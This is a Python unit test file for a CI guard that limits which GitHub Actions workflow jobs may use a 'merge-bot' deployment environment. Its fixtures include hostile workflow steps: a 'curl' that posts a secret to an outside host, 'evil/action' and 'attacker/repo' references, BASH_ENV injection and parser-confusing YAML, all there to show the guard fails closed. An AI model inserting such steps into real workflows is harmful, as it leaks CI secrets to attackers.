import json
import os
import re
import tempfile
import unittest

from botvaerk_checks import runner
from botvaerk_checks.api import Status
from botvaerk_checks.checks.build_merge_bot_env_only import MergeBotEnvOnly
from botvaerk_checks.config import Config, Profile
from botvaerk_checks.context.fixture import FixtureContext
from botvaerk_merge_bot import PROTECTED_PREFIXES

W = ".github/workflows/"
BOT = W + "bot.yml"
NEW = W + "new.yml"
ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..")


def read(path):
    with open(os.path.join(ROOT, path), encoding="utf-8") as f:
        return f.read()


def wf(env="", extra="", jobs=""):
    return f"name: x\non: push\n{extra}jobs:\n  a:\n    runs-on: x\n{env}    steps:\n      - run: echo hi\n{jobs}"


def allow(path=BOT, *jobs):
    return {"file": path, "jobs": list(jobs or ("a",))}


SHA1, SHA2, SHA3 = "1" * 40, "2" * 40, "3" * 40
TK = "duroflex/botvaerk/.github/workflows/reusable-next-bot.yml@"


def call(uses="./.github/workflows/reusable-next-bot.yml", ref="main", extra="", top="", on="workflow_dispatch"):
    """A caller whose job `a` hands the environment to a reusable workflow, as the merge bot's own callers do."""
    toolkit = f"      toolkit_ref: {ref}\n" if ref else ""
    return (f"name: x\non:\n  {on}:\n{top}jobs:\n  a:\n    uses: {uses}\n    secrets:\n      k: ${{{{ secrets.K }}}}\n"
            f"{extra}    with:\n      push_environment: merge-bot\n{toolkit}")


def run(head, base=None, params=None, path=NEW, changes=None):
    params = {"allowed_files": [allow()]} if params is None else params
    ctx = FixtureContext({"changed_files": [path], "files": {path: head} if head is not None else {},
                          "pr_file_changes": changes or []})
    with tempfile.TemporaryDirectory() as d:
        if base is not None:
            os.makedirs(os.path.join(d, W))
            with open(os.path.join(d, path), "w", encoding="utf-8") as f:
                f.write(base)
        view = runner.TrustedView(ctx, Config({"params": {"build.merge-bot-env-only": params}}), Profile(""), trusted_dir=d)
        return MergeBotEnvOnly().run(view)


class MergeBotEnvOnlyTest(unittest.TestCase):
    def assertFails(self, *texts, **kw):
        for text in texts:
            with self.subTest(text=text):
                r = run(text, **kw)
                self.assertEqual(r.status, Status.FAIL, r.findings)

    def assertPasses(self, *texts, **kw):
        for text in texts:
            with self.subTest(text=text):
                r = run(text, **kw)
                self.assertEqual(r.status, Status.PASS, r.findings)

    def test_allowed_file_passes(self):
        self.assertPasses(call(), call(ref=None), path=BOT)

    def test_disallowed_file_fails(self):
        r = run(wf("    environment: merge-bot\n"))
        self.assertEqual(r.status, Status.FAIL)
        self.assertIn(f"{NEW} job a: environment is merge-bot", r.findings[0])
        self.assertFails(wf("    environment: ' Merge-Bot '\n"), wf('    "environment": "merge-bot"  # x\n'),
                         wf("    Environment: MERGE-BOT\n"), wf("    environment: >-\n      merge-bot\n"),
                         "\ufeff" + wf("    environment: merge-bot\n"))

    def test_mapping_form_fails(self):
        self.assertFails(wf("    environment:\n      name: merge-bot\n      url: x\n"),
                         wf("    environment:\n      url: x\n      Name: merge-bot\n"),
                         wf("    environment: {name: merge-bot}\n"), wf("    environment:\n      url: x\n"),
                         wf("    environment:\n      - merge-bot\n"))

    def test_expression_fails(self):
        self.assertFails(wf("    environment: ${{ vars.E }}\n"), wf("    environment:\n      name: ${{ inputs.e }}\n"),
                         wf("    environment:\n"))

    def test_push_environment(self):
        call = "on: push\njobs:\n  a:\n    uses: ./.github/workflows/reusable-next-bot.yml\n    with:\n      push_environment: {}\n"
        self.assertFails(call.format("merge-bot"), call.format("${{ vars.E }}"), call.format("x").replace(
            "with:\n      push_environment: x", "with: {push_environment: merge-bot}"))
        self.assertPasses(call.format("staging"), call.format("''"))

    def test_other_environments_pass(self):
        self.assertPasses(wf(), wf("    environment: production\n"), wf("    environment:\n      name: staging\n"),
                          wf("    # environment: merge-bot\n"))

    def test_malformed_and_unreadable_fail_closed(self):
        env = "    environment: merge-bot\n"
        self.assertFails(
            "jobs: [\n", "not yaml at all\n", "on: push\n", "jobs: {a: {environment: merge-bot}}\n",
            "jobs:\n  a: {environment: merge-bot}\n", "x: &e merge-bot\njobs:\n  a:\n    environment: *e\n",
            wf() + "---\n" + wf(env), wf("    environment: a\n    environment: merge-bot\n"),
            # a quote or bracket left open, to make the reader and YAML disagree about where a job starts
            wf("    if: 'x''\n  z: |\n      '\n" + env), wf("    if: [a,\n  z: |\n      ]\n" + env),
            wf("    if: ['a'',\n  z: |\n      ']\n" + env),
            wf(extra="x:\n  - - 'a\n  y: |\n    '\n"))
        r = run(None)
        self.assertEqual(r.status, Status.FAIL)
        self.assertIn("cannot be read", r.findings[0])

    def test_unchanged_job_is_not_judged(self):
        base = wf("    environment: ${{ inputs.e }}\n")
        other = "  b:\n    runs-on: x\n"
        self.assertPasses(base, base + other, "# top\n" + base, base=base)
        self.assertFails(base + "  b:\n    runs-on: x\n    environment: merge-bot\n",
                         base.replace("echo hi", "echo ${{ secrets.K }}"),
                         base.replace("jobs:", "env:\n  BASH_ENV: x\njobs:"), base=base)
        self.assertFails(base, base="not yaml\n")

    def test_indentation_change_inside_a_script_counts(self):
        base = wf("    environment: merge-bot\n").replace("run: echo hi", "run: |\n          if x:\n            y()\n          z()")
        self.assertPasses(base, base=base)
        self.assertFails(base.replace("          z()", "            z()"), base=base)

    def test_unchanged_workflows_and_removed_files(self):
        r = run("x", path="src/a.py")
        self.assertEqual(r.status, Status.SKIP)
        r = run(None, changes=[{"filename": NEW, "status": "removed"}])
        self.assertEqual(r.status, Status.SKIP)

    def test_only_the_listed_job_of_an_allowed_file(self):
        env = "    environment: merge-bot\n"
        other = wf(env, jobs="  b:\n    runs-on: x\n" + env)
        r = run(other, base=wf(env), path=BOT)
        self.assertEqual((r.status, len(r.findings)), (Status.FAIL, 1), r.findings)
        self.assertIn(f"{BOT} job b: environment is merge-bot", r.findings[0])
        self.assertFails(wf(jobs="  b:\n    uses: ./.github/workflows/r.yml\n    with:\n      push_environment: merge-bot\n"),
                         base=wf(), path=BOT)
        self.assertPasses(wf(env, jobs="  b:\n    runs-on: x\n"), base=wf(env), path=BOT)
        self.assertFails(wf(env), path=NEW)

    def test_allowed_call_job_shape(self):
        base = call()
        self.assertPasses(call(extra="    if: true\n    needs: [b]\n"), base=base, path=BOT)
        bad = (call(ref="my-branch"), call(ref="${{ github.sha }}"), call(ref=SHA1),
               call(extra="    steps:\n      - run: echo ${{ secrets.K }}\n"), call(extra="    runs-on: x\n"),
               call(extra="    environment: merge-bot\n"), call().replace("    secrets:\n      k: ${{ secrets.K }}\n",
                                                                          "    secrets: inherit\n"),
               call().replace("toolkit_ref: main", "Toolkit_Ref: x"),
               call().split("    with:")[0] + "    with: {toolkit_ref: x}\n")
        self.assertFails(*bad, base=base, path=BOT)
        self.assertFails(call(ref="my-branch"), path=BOT)   # without a base copy too

    def test_allowed_steps_job_cannot_be_added_or_changed(self):
        base = wf("    environment: merge-bot\n")
        bad = (base + "      - uses: evil/action@main\n", base + "      - run: curl x -d ${{ secrets.K }}\n",
               base.replace("echo hi", "echo ${{ secrets.K }}"), base.replace("runs-on: x", "runs-on: y"),
               base.replace("    steps:", "    env:\n      BASH_ENV: x\n    steps:"))
        self.assertFails(*bad, base=base, path=BOT)
        self.assertFails(base, path=BOT)
        self.assertPasses(base, "# note\n" + base, base=base, path=BOT)

    def test_re_pin(self):
        old, new = TK + SHA1, TK + SHA2
        params = {"allowed_files": [allow()], "allowed_reusables": [old, new]}
        base = call(old, SHA1)
        self.assertPasses(call(new, SHA2), base=base, path=BOT, params=params)
        self.assertFails(call(new, SHA1), call(old, SHA2), call(TK + SHA3, SHA3), call(new, "main"),
                         base=base, path=BOT, params=params)

    def test_workflow_level_changes_of_an_allowed_file(self):
        base = call()
        bad = (call(on="pull_request_target"), base.replace("on:\n", "on:\n  push:\n"),
               call(top="env:\n  X: y\n"), call(top="defaults:\n  run:\n    shell: x\n"),
               call(top="permissions: write-all\n"), call(top="concurrency: x\n"),
               base.replace("  workflow_dispatch:\n", ""))
        self.assertFails(*bad, base=base, path=BOT)
        self.assertPasses(base.replace("name: x", "name: y"), "# c\n" + base, base=base, path=BOT)
        r = run(call(on="push"), base=base, path=BOT)
        self.assertIn("workflow level: on differs from the base", r.findings[0])
        self.assertPasses(wf().replace("on: push", "on: pull_request"), base=wf())   # not an allowed file

    def test_triggers_of_an_allowed_file_without_a_base_copy(self):
        for on in ("on: push\n", "on: [push]\n", "on: [workflow_dispatch]\n", "on:\n  - pull_request\n",
                   "on:\n  pull_request_target:\n", "on:\n  - a: b\n", "on:\n"):
            with self.subTest(on=on):
                self.assertFails(call().replace("on:\n  workflow_dispatch:\n", on), path=BOT)
        for on in ("on: workflow_call\n", "on:\n  - schedule\n  - workflow_run\n"):
            with self.subTest(on=on):
                self.assertPasses(call().replace("on:\n  workflow_dispatch:\n", on), path=BOT)

    def test_job_level_uses(self):
        call = "on: push\njobs:\n  a:\n    uses: {}\n"
        sha = "a" * 40
        pinned = f"o/r/.github/workflows/x.yml@{sha}"
        bad = (f"duroflex/botvaerk/.github/workflows/evil.yml@{sha}", "attacker/repo/.github/workflows/x.yml@main",
               "./.github/workflows/../x.yml", "./elsewhere/x.yml", f"./.github/workflows/x.yml@{sha}", "[x]")
        self.assertFails(*(call.format(u) for u in bad))
        self.assertFails(*(call.format(u) for u in bad), path=BOT)   # an allowed job too
        self.assertFails(wf(jobs="  b:\n    Uses: o/r/.github/workflows/x.yml@main\n"), base=wf())
        self.assertFails("on: push\njobs:\n  a:\n    uses:\n      x: y\n")   # not a string at all
        self.assertPasses(call.format("./.github/workflows/x.yml"), call.format("'./.github/workflows/x.yaml'"))
        params = {"allowed_files": [], "allowed_reusables": [pinned]}
        self.assertPasses(call.format(pinned), params=params)
        self.assertFails(call.format(pinned[:-1] + "b"), call.format(pinned.replace("x.yml", "y.yml")), params=params)
        self.assertPasses(call.format(bad[1]), base=call.format(bad[1]))   # unchanged jobs are not judged

    def test_allowed_reusables_must_be_pinned(self):
        path = "o/r/.github/workflows/x.yml@"
        for value in (path + "a" * 40, [path + "main"], [path + "a" * 39], [path + "a" * 41], [path + "A" * 40], [1]):
            with self.subTest(value=value):
                r = run(wf(), params={"allowed_files": [], "allowed_reusables": value})
                self.assertEqual(r.status, Status.FAIL)
                self.assertIn("allowed_reusables must be", r.findings[0])

    def test_a_rewritten_path_that_is_also_a_rename_source_is_judged(self):
        changes = [{"filename": W + "b.yml", "status": "renamed", "previous_filename": NEW},
                   {"filename": NEW, "status": "added"}]
        r = run(wf("    environment: merge-bot\n"), changes=changes)
        self.assertEqual(r.status, Status.FAIL, r.findings)

    def test_params(self):
        env = wf("    environment: merge-bot\n")
        self.assertEqual(run(env, params={}).status, Status.SKIP)
        self.assertEqual(run(env, params={"allowed_files": []}, path=BOT).status, Status.FAIL)
        for bad in (BOT, [BOT], [{"file": BOT}], [{"file": BOT, "jobs": "a"}], [dict(allow(), extra=1)],
                    [{"file": BOT, "jobs": [1]}], [{"file": BOT, "jobs": ["a", None]}]):
            with self.subTest(bad=bad):
                r = run(env, params={"allowed_files": bad}, path=BOT)
                self.assertEqual(r.status, Status.FAIL)
                self.assertIn("allowed_files must be", r.findings[0])
        self.assertEqual(run(env, params={"allowed_files": [], "environment": ""}).status, Status.FAIL)
        prod = {"allowed_files": [], "environment": "prod"}
        self.assertEqual(run(env, params=prod).status, Status.PASS)
        self.assertEqual(run(wf("    environment: Prod\n"), params=prod).status, Status.FAIL)


class MergeBotEnvOnlyWiringTest(unittest.TestCase):
    """Botvaerk's own config and workflows."""

    def setUp(self):
        self.params = json.loads(read(".botvaerk/config.json"))["params"]["build.merge-bot-env-only"]
        self.files = sorted(W + n for n in os.listdir(os.path.join(ROOT, W)) if n.endswith((".yml", ".yaml")))

    def judge_all(self, extra=None, base=None):
        """Every workflow of this repo judged as new (no base copy), or against the copies under `base`."""
        files = {p: read(p) for p in self.files}
        files.update(extra or {})
        ctx = FixtureContext({"changed_files": sorted(files), "files": files, "pr_file_changes": []})
        view = runner.TrustedView(ctx, Config({"params": {"build.merge-bot-env-only": self.params}}), Profile(""),
                                  trusted_dir=base)
        return MergeBotEnvOnly().run(view)

    def test_this_repo_passes(self):
        r = self.judge_all(base=ROOT)
        self.assertEqual(r.status, Status.PASS, r.findings)

    def test_the_bot_callers_pass_on_shape_alone(self):
        """As new, only the job that runs steps with the key is left for the owner."""
        r = self.judge_all()
        self.assertEqual(len(r.findings), 1, r.findings)
        self.assertIn(W + "reusable-next-bot.yml job next: runs steps", r.findings[0])
        edited = {W + "merge-bot.yml": read(W + "merge-bot.yml").replace("action: queue", "action: queue   # x")
                  .replace("action: watch", "action: watch   # x").replace('group_size: "1"', 'group_size: "2"')}
        self.assertIn('group_size: "2"', edited[W + "merge-bot.yml"])
        r = self.judge_all(edited, base=ROOT)
        self.assertEqual(r.status, Status.PASS, r.findings)

    def test_another_workflow_using_the_environment_fails(self):
        r = self.judge_all({NEW: wf("    environment: merge-bot\n")}, base=ROOT)
        self.assertEqual(r.status, Status.FAIL)
        self.assertEqual(len(r.findings), 1, r.findings)
        self.assertIn(f"{NEW} job a: environment is merge-bot", r.findings[0])

    def test_allowed_files_exist_and_are_protected(self):
        allowed = self.params["allowed_files"]
        self.assertEqual(allowed, [allow(W + "merge-bot.yml", "queue", "watch"), allow(W + "reusable-next-bot.yml", "next")])
        for path in [a["file"] for a in allowed]:
            self.assertIn(path, self.files)
            self.assertTrue(path.startswith(PROTECTED_PREFIXES), path)

    def test_job_compares_the_live_head_on_both_events(self):
        job = re.search(r"(?ms)^  merge-bot-env-only:\n.*?(?=^  # |\Z)", read(W + "pr-checks.yml")).group(0)
        step = job.split("- name: Read the PR\n")[1].split("- name: ")[0]
        self.assertNotIn("\n        if:", step)
        self.assertIn("RUN_SHA: ${{ github.event.pull_request.head.sha || github.sha }}", step)
        self.assertIn("PR: ${{ github.event.pull_request.number || inputs.pr }}", step)
        self.assertRegex(step, r'if \[ "\$head" != "\$RUN_SHA" \]; then\n.*\n +fi')
        self.assertIn("exit 1", step.split('"$head" != "$RUN_SHA"')[1].split("fi\n")[0])

    def test_job_runs_the_base_engine_and_fails_closed(self):
        job = re.search(r"(?ms)^  merge-bot-env-only:\n.*?(?=^  # |\Z)", read(W + "pr-checks.yml")).group(0)
        self.assertIn("name: merge-bot-env-only", job)
        self.assertIn("ref: ${{ github.event.pull_request.base.sha || steps.pr.outputs.base }}", job)
        self.assertEqual(job.count("actions/checkout@"), 1)
        self.assertIn("working-directory: trusted-base/toolkit", job)
        self.assertIn('--trusted-root "$GITHUB_WORKSPACE/trusted-base" --only build.merge-bot-env-only', job)
        self.assertIn("the guard fails closed\"; exit 1", job)
        self.assertNotIn("PYTHONPATH", job)


if __name__ == "__main__":
    unittest.main()
